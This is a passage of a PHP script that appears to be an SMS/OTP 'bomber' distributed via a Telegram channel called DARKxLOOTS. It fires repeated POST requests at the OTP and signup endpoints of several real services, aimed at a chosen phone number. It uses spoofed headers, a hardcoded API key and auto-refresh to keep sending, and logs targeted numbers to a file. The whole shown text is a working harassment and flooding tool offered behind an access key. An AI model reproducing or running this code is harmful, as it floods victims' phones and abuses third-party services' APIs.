'accept-encoding: gzip',
'x-rewardme-apikey:sdjhU(!&327dhsh*^!@6',
'accept:*/*',
'content-type:application/json'
);
$responce59=ksa($url59,$data59,$headers59,'POST','1');


    
    $url60="https://accounts.windseworld.com/v2/register/send-otp?mobile='.$number.'";
    
$data60='';
$headers60=array('host: accounts.windseworld.com',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data60).'',
'accept-encoding: gzip',
'Connection:Keep-Alive',
'Accept:application/json'

);
$responce60=ksa($url60,$data60,$headers60,'POST','1');

$url61="https://api.blackbuck.com/demand-wrapper/demand/v1/signUp";
    
$data61='{"imei":"","otp_hash":"(FU*K)","contact_number":"'.$number.'"}';
$headers61=array('host: api.blackbuck.com',

'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data61).'',
'accept-encoding: gzip',

'content-type:application/json; charset=UTF-8',
'x-device-id:'.substr(md5($number),0,16).'',
'x-source-id:DEMAND_APP'
);
$responce61=ksa($url61,$data61,$headers61,'POST','0');
    






  echo '<div class="alert alert-success">DARKxLOOTS »» Sent To '.$number.'</div>';
  echo'<meta http-equiv="refresh" content="0">';
 header("Refresh:; url=https://telegram.dog/darkxloots");

$data_file="xyz.json";
$filename="tk.json";   
if(!file_exists($filename)){ 
$counter= 0; 
} else $counter = file_get_contents ($filename); $counter++; file_put_contents($filename, $counter);
date_default_timezone_set("Asia/Kolkata");
$dt=date("d-m-y h:i:s A");

if(!file_exists($data_file)) { 
$fh = fopen($data_file, 'w+'); 
fwrite($fh, $message);
 }
$current_data = file_get_contents($data_file);
$array_data = json_decode($current_data, 1);
$printdata=array("Msg"=>"$msg","Date"=>"$dt");
$array_data[$number] = $printdata; 
$final_data = json_encode($array_data, JSON_PRETTY_PRINT);
if(file_put_contents($data_file, $final_data));

}
else
{

  echo '<div class="alert alert-dark">Invalid Access KEY</div>';

}
}


?>


  
<hr><a href="https://telegram.dog/darkxloots" class="btn btn-outline-primary btn-lg" role="button" aria-disabled="true">GET KEY</a>

$responce56=ksa($url56,$data56,$headers56,'POST','0');
